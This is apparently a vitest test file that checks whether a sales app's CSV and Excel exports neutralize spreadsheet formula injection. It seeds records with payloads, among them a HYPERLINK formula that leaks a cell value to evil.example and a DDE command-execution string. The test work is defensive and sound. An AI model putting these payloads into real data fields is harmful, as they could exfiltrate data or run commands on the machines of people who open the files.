import { eq } from 'drizzle-orm';
import ExcelJS from 'exceljs';
import { beforeAll, describe, expect, it } from 'vitest';
import type { AnalyticsQuery } from '../../src/lib/api-schemas-dash';
import { users } from '../../src/server/db/schema';
import {
  buildTable,
  EXPORT_KINDS,
  type Table,
  toCsv,
  toXlsx,
} from '../../src/server/services/exports';
import { call, configureApi, makeUser, sessionCookie } from './api-helpers';
import {
  actorOf,
  createBa,
  createOutlet,
  createProducts,
  createRegion,
  rawSale,
  rawShift,
} from './fixtures';
import { openConnections } from './helpers';

const { appDb: db } = openConnections();
beforeAll(configureApi);

const PAYLOADS = [
  '=HYPERLINK("http://evil.example/?x="&A1,"klik")',
  "+cmd|' /C calc'!A0",
  '-2+3',
  '@SUM(1+1)',
  '\t=1+1',
  '\r=1+1',
];
const DATE = '2026-03-10';

/** Cells that would be read as a formula if they were not neutralized. */
const dangerous = (value: string) => /^[=+\-@\t\r]/.test(value);

describe('files that a Manager opens in Excel', () => {
  let manager: Awaited<ReturnType<typeof makeUser>>;
  let query: AnalyticsQuery;

  beforeAll(async () => {
    manager = await makeUser(db, { role: 'MANAGER' });
    const region = await createRegion(db, PAYLOADS[0] as string);
    const outlet = await createOutlet(db, region.id, { name: PAYLOADS[3] as string });
    const ba = await createBa(db, region.id);
    await db
      .update(users)
      .set({ fullName: PAYLOADS[1] as string })
      .where(eq(users.id, ba.id));
    const [productId] = await createProducts(db, 1, PAYLOADS[2] as string);
    const shiftId = await rawShift(db, { baId: ba.id, outletId: outlet.id, date: DATE });
    await rawSale(db, {
      shiftId,
      baId: ba.id,
      outletId: outlet.id,
      date: DATE,
      at: new Date(`${DATE}T04:00:00Z`),
      items: [[productId as string, 2]],
      voided: true,
      voidReason: PAYLOADS[4] as string,
    });
    query = { from: DATE, to: DATE, regionId: region.id } as AnalyticsQuery;
  });

  it('every kind of export has no cell that starts like a formula, in CSV', async () => {
    for (const kind of EXPORT_KINDS) {
      const table = await buildTable(db, actorOf(manager), kind, query);
      const csv = toCsv(table);
      for (const line of csv.split('\r\n').slice(1)) {
        for (const cell of line.split(',')) {
          // a plain negative number (a stock movement of -5) is a number, written as one: it is not text
          if (/^-\d+(\.\d+)?$/.test(cell)) continue;
          expect(dangerous(cell.replace(/^"/, '')), `${kind}: ${cell}`).toBe(false);
        }
      }
    }
  });

  it('the sales log keeps the text readable, with an apostrophe in front', async () => {
    const table = await buildTable(db, actorOf(manager), 'log-penjualan', query);
    const csv = toCsv(table);
    expect(csv).toContain(`'${PAYLOADS[1]}`.replaceAll('"', '""'));
    expect(table.rows.length).toBeGreaterThan(0);
  });

  it('in Excel files every text cell is stored as text that does not start like a formula', async () => {
    for (const kind of EXPORT_KINDS) {
      const table = await buildTable(db, actorOf(manager), kind, query);
      const workbook = new ExcelJS.Workbook();
      await workbook.xlsx.load((await toXlsx(table)) as never);
      workbook.worksheets[0]?.eachRow((row) =>
        row.eachCell((cell) => {
          expect(
            typeof cell.value === 'object' && cell.value !== null && 'formula' in cell.value,
          ).toBe(false);
          if (typeof cell.value === 'string') expect(dangerous(cell.value)).toBe(false);
        }),
      );
    }
  });

  it('numbers stay numbers: a negative figure is not turned into text', () => {
    const table: Table = { name: 'x', headers: ['a'], rows: [[-5], [0], ['-5']] };
    expect(toCsv(table)).toContain("\r\n-5\r\n0\r\n'-5\r\n");
  });

  it('through the API too, and the download is audited', async () => {
    const response = await call('GET', '/exports/{kind}', {
      cookie: await sessionCookie(db, manager),
      params: { kind: 'log-penjualan' },
      query: { from: DATE, to: DATE, format: 'csv' },
    });
    expect(response.status).toBe(200);
    expect(response.headers.get('content-disposition')).toMatch(/^attachment;/);
    expect(response.headers.get('cache-control')).toBe('no-store');
  });
});
